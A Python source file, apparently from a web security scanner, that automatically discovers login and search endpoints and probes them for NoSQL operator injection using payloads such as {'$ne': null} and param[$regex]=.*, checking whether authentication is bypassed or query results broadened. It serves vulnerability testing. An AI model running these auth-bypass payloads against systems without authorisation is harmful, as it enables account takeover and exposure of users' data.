#!/usr/bin/env python3
"""Generic NoSQL (operator) injection probe.

MongoDB/MarsDB-style backends accept query *operators* ($ne, $gt, $regex, $nin)
in place of scalar values. When an app drops request input straight into a query
object, an attacker substitutes an operator for a string and changes the query's
meaning: authentication passes without a password ({"$ne": null}), or a search
that should match one random token suddenly matches every row ({"$regex": ".*"}).

This probe detects that generically and NON-DESTRUCTIVELY:

  1. Discover endpoints by mining the app's OWN JS bundles (path literals + the
     paths passed to HTTP .post(...) calls) plus any endpoints handed in from the
     crawl. No hardcoded routes, params, or payloads.

  2. AUTH-BYPASS test (JSON bodies, read-only): send a baseline login body with
     random string credentials (must FAIL), then the same body with a universal
     NoSQL operator object in the credential field(s). If a request that should
     fail instead returns a session, authentication was bypassed.

  3. RESULT-BROADENING test (GET query params, read-only): for a discovered URL
     with a query parameter, request it with a random scalar (expect ~no rows),
     then with a bracket-notation operator (param[$ne]=.. / param[$regex]=.*,
     which Express/qs parse into an operator object). If the operator makes a
     query that matched ~nothing suddenly return many rows, the param is
     injectable.

Everything is differential against a baseline, so a normally-permissive endpoint
cannot produce a false positive. Only GET and login-style POST are issued -- never
PATCH/PUT/DELETE, and no timing/$where payloads -- so the probe never writes data
or stalls a backend.

Usage:
    nosqli-probe <seed-url> [<discovered-url> ...]

Auth/UA via the generic NANOSTRIKE_COOKIE / NANOSTRIKE_USER_AGENT env vars.
"""
import os, sys, re, json, urllib.request, urllib.parse, ssl, random, string

UA = os.environ.get("NANOSTRIKE_USER_AGENT",
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
COOKIE = os.environ.get("NANOSTRIKE_COOKIE", "")
MAX_ENDPOINTS = int(os.environ.get("NANOSTRIKE_API_ENDPOINTS", "25"))
MAX_QUERY_URLS = int(os.environ.get("NANOSTRIKE_NOSQL_QURLS", "30"))

_SSL = ssl.create_default_context()
_SSL.check_hostname = False
_SSL.verify_mode = ssl.CERT_NONE

# Generic credential field names. Target-agnostic (same set as the SQL probe).
ID_FIELDS = ["email", "username", "user", "login", "mail", "userName", "name", "account"]
SECRET_FIELDS = ["password", "pass", "passwd", "pwd", "secret", "pin"]

# Universal NoSQL operator payloads expressed as JSON objects (for bodies).
# Each should make a credential field match "anything" without knowing a value.
OP_OBJS = [
    {"$ne": None},
    {"$gt": ""},
    {"$ne": "x"},
    {"$regex": ".*"},
    {"$nin": ["x"]},
]
# Bracket-notation operators for query strings (qs/Express parse these to objects).
# Value filled with a random token so $ne/$nin exclude only a non-existent value.
OP_QS = ["[$ne]", "[$gt]", "[$nin][]", "[$regex]"]

# A path looks like authentication if it mentions one of these (generic).
AUTH_RE = re.compile(r"(login|sign[-_]?in|authenticate|/auth|session|token|logon)", re.I)
# Endpoint path literals and the paths handed to `.post(...)` in the bundles.
PATH_LIT_RE = re.compile(r"[\"'`](/(?:rest|api|auth|v\d+)/[A-Za-z0-9/_-]+)[\"'`]")
POST_PATH_RE = re.compile(
    r"\.post\([^,)]*?[\"'`]([^\"'`]*?/[A-Za-z0-9/_-]*"
    r"(?:login|signin|authenticate|session|token|auth)[A-Za-z0-9/_-]*)[\"'`]", re.I)


def fetch(url):
    try:
        req = urllib.request.Request(url, headers={"User-Agent": UA})
        if COOKIE:
            req.add_header("Cookie", COOKIE)
        with urllib.request.urlopen(req, timeout=20, context=_SSL) as r:
            return r.status, r.read(8 * 1024 * 1024).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read(1024 * 1024).decode("utf-8", "replace")
        except Exception:
            return e.code, ""
    except Exception:
        return 0, ""


def rnd(n=10):
    return "".join(random.choice(string.ascii_lowercase) for _ in range(n))


def post_json(url, body):
    data = json.dumps(body).encode()
    req = urllib.request.Request(url, data=data, method="POST",
                                 headers={"User-Agent": UA,
                                          "Content-Type": "application/json",
                                          "Accept": "application/json"})
    if COOKIE:
        req.add_header("Cookie", COOKIE)
    try:
        with urllib.request.urlopen(req, timeout=20, context=_SSL) as r:
            return r.status, r.read(65536).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read(65536).decode("utf-8", "replace")
        except Exception:
            return e.code, ""
    except Exception:
        return 0, ""


TOKEN_RE = re.compile(r'("?(token|authentication|access_token|jwt|bearer|sessionid)"?\s*[:=])'
                      r'|(\beyJ[A-Za-z0-9_-]{10,}\.)', re.I)


def granted(status, text):
    return status in (200, 201) and (TOKEN_RE.search(text) or len(text) > 60)


def body_with(id_value, secret_value):
    b = {}
    for f in ID_FIELDS:
        b[f] = id_value
    for f in SECRET_FIELDS:
        b[f] = secret_value
    return b


def row_count(text):
    """Best-effort count of result rows in a JSON response.

    Returns an int when the shape is recognisable (top-level array, or a dict
    with a data/rows/results/items/records array), else None. Returning None
    means "cannot measure" -> the broadening test makes no claim (honesty)."""
    try:
        obj = json.loads(text)
    except Exception:
        return None
    if isinstance(obj, list):
        return len(obj)
    if isinstance(obj, dict):
        for k in ("data", "rows", "results", "items", "records", "docs"):
            v = obj.get(k)
            if isinstance(v, list):
                return len(v)
    return None


def discover_endpoints(seed, extra):
    base = "{0.scheme}://{0.netloc}".format(urllib.parse.urlparse(seed))
    _, root = fetch(base + "/")
    js_urls = [urllib.parse.urljoin(base + "/", s)
               for s in re.findall(r'<script[^>]+src="([^"]+)"', root, re.I)]
    js_urls += [u for u in extra if re.search(r"\.(m?js)(\?|$)", u, re.I)]
    js_urls = list(dict.fromkeys(js_urls))[:10]

    paths = set()
    for u in js_urls:
        _, body = fetch(u)
        if not body:
            continue
        for m in PATH_LIT_RE.findall(body):
            paths.add(m)
        for m in POST_PATH_RE.findall(body):
            if m.startswith("/"):
                paths.add(m)
    for u in extra:
        p = urllib.parse.urlparse(u).path
        if p.startswith("/"):
            paths.add(p)
    auth = sorted(p for p in paths if AUTH_RE.search(p))
    # Discovered URLs that already carry a query parameter (search surfaces).
    q_urls = []
    for u in extra:
        pr = urllib.parse.urlparse(u)
        if pr.query and re.match(r"^https?://", u):
            q_urls.append(u)
    q_urls = list(dict.fromkeys(q_urls))[:MAX_QUERY_URLS]
    return base, auth[:MAX_ENDPOINTS], q_urls


def test_auth_bypass(base, auth_paths):
    proven = []
    for path in auth_paths:
        url = base + path
        bstatus, btext = post_json(url, body_with(rnd() + "@" + rnd() + ".com", rnd()))
        if granted(bstatus, btext):
            continue  # endpoint grants to random creds -> not a usable differential
        for op in OP_OBJS:
            istatus, itext = post_json(url, body_with(op, op))
            if granted(istatus, itext):
                tok = "token" if TOKEN_RE.search(itext) else "2xx session"
                print("[PROVEN] NoSQLi auth-bypass: POST %s | operator %s granted a %s "
                      "(baseline %s -> injected %s)"
                      % (path, json.dumps(op), tok, bstatus, istatus))
                proven.append(path)
                break
    return proven


def test_broadening(q_urls):
    """For each query param, compare a random-scalar baseline to an operator
    injection and flag a param whose operator form returns many MORE rows."""
    proven = []
    seen = set()
    for u in q_urls:
        pr = urllib.parse.urlparse(u)
        params = urllib.parse.parse_qsl(pr.query, keep_blank_values=True)
        if not params:
            continue
        base_pfx = "{0.scheme}://{0.netloc}{0.path}".format(pr)
        for idx, (pname, _pval) in enumerate(params):
            key = (pr.path, pname)
            if key in seen:
                continue
            seen.add(key)
            token = rnd()
            # Baseline: this param = a random scalar, others unchanged.
            b_params = list(params)
            b_params[idx] = (pname, token)
            bstatus, btext = fetch(base_pfx + "?" + urllib.parse.urlencode(b_params))
            bcount = row_count(btext)
            if bcount is None:
                continue  # unmeasurable shape -> no claim
            for opq in OP_QS:
                i_params = [(k, v) for (k, v) in params if k != pname]
                if opq == "[$regex]":
                    i_params.append((pname + opq, ".*"))
                else:
                    i_params.append((pname + opq, token))
                istatus, itext = fetch(base_pfx + "?" + urllib.parse.urlencode(i_params))
                icount = row_count(itext)
                if icount is None:
                    continue
                # Conservative: baseline essentially empty, operator returns a
                # real population AND a large multiple of the baseline.
                if bcount <= 1 and icount >= 5 and icount >= max(bcount, 1) * 3:
                    print("[PROVEN] NoSQLi query-broadening: GET %s | param %r operator %s "
                          "widened results %d -> %d rows"
                          % (pr.path, pname, opq, bcount, icount))
                    proven.append((pr.path, pname))
                    break
    return proven


def main():
    if len(sys.argv) < 2:
        print("usage: nosqli-probe <seed-url> [<url> ...]", file=sys.stderr)
        return 2
    seed = sys.argv[1]
    if not re.match(r"^https?://", seed):
        seed = "http://" + seed
    extra = sys.argv[2:]

    base, auth_paths, q_urls = discover_endpoints(seed, extra)
    print("[nosqli] auth-like endpoints: %d ; query URLs: %d"
          % (len(auth_paths), len(q_urls)), file=sys.stderr)

    proven = []
    if auth_paths:
        proven += test_auth_bypass(base, auth_paths)
    else:
        print("[nosqli] no authentication endpoints discovered", file=sys.stderr)
    if q_urls:
        proven += test_broadening(q_urls)
    else:
        print("[nosqli] no query-parameter URLs discovered", file=sys.stderr)

    print("[nosqli] %d NoSQL-injectable point(s)" % len(proven), file=sys.stderr)
    return 0


if __name__ == "__main__":
    sys.exit(main())
